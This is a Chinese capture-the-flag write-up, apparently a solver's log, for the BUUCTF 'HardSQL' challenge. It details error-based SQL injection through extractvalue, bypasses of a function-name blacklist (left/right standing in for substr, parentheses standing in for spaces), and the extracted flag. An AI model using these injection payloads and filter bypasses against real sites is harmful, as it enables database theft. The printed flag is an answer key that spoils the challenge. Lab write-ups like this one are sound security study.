# [极客大挑战 2019] HardSQL · 报错注入 + 函数黑名单绕行

- 日期：2026-11-12（连刷 20 题 · 第 2 题）
- 方向：Web / SQL 报错注入（BUUCTF）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{98a1963c-b55e-410a-ab1b-8a165f26cc00}`

## 信号

1. 首页表单 `action="check.php" method="GET"`——**不是** POST 到根路径。第一次全打根路径，8 个 payload 响应长度全部 3224，零区分度。
2. 打到 `check.php` 后立刻分层：`1` → `NO,Wrong username password！`；`1'` → 明文 MySQL 语法错误；`1'#` → 又回正常提示。
3. 有明文报错 = 可以直接读语句形状，也能用报错把数据带出来。

## 假设与排序

- **H1**：报错注入（`extractvalue` / `updatexml`），因为有明文 SQL 错误 → 先验最高。
- H2**：布尔盲注**（`if(...,1,2)` 两种文案）→ 备用。
- H3：union 回显 → 页面没有回显位，排除。

## 验证

确认可用与不可用，逐词探边界：

| payload 片段 | 结果 |
|---|---|
| `1'^1#` | `Login Success!!` → `^` 可用、`#` 可用、无空格 |
| `extractvalue(1,concat(0x7e,(select(database()))))` | `XPATH syntax error: '~geek'` |
| `...from(information_schema.tables)where(table_schema=database())` | `你可别被我逮住了，臭弟弟`（WAF） |
| `substr(...)` / `mid(...)` / `substring(...)` | 全部 WAF |
| `left(...)` / `right(...)` | **可用** |
| `group_concat(table_name))from(information_schema.tables)` | 可用，输出被截到 32 字符 |

用 `right()` 直接看到表名尾部：`...nsaction_registry,user,H4rDsq1`。

`H4rDsq1` 的列是 `id, username, password`（`flag` 列不存在），flag 在 `password` 里：

```
left((select(password)from(H4rDsq1)),30)  -> CTF2{98a1963c-b55e-410a-ab1b-8
right((select(password)from(H4rDsq1)),30) -> c-b55e-410a-ab1b-8a165f26cc00}
```

重叠 `c-b55e-410a-ab1b-8` 拼合得完整 flag。

## 突破口

WAF 黑名单是**逐个函数名**列的，不是按语义封的。`substr` 被拦不代表"截断"这个能力被拦——`left`/`right` 语义等价、名字不在名单里。**过滤词表画的是形状，不是能力边界**（信条 #3 再次命中）。

## 陷阱

- **端点错判**：表单一上来就是 `GET check.php`，打根路径 8 次全是同一个静态页，很容易误判"没有注入点"。先看 `<form action>` 再发 payload。
- XPATH 报错只能吐 32 字节，长数据必须左右分段拼，别指望 `group_concat` 一次吐完。
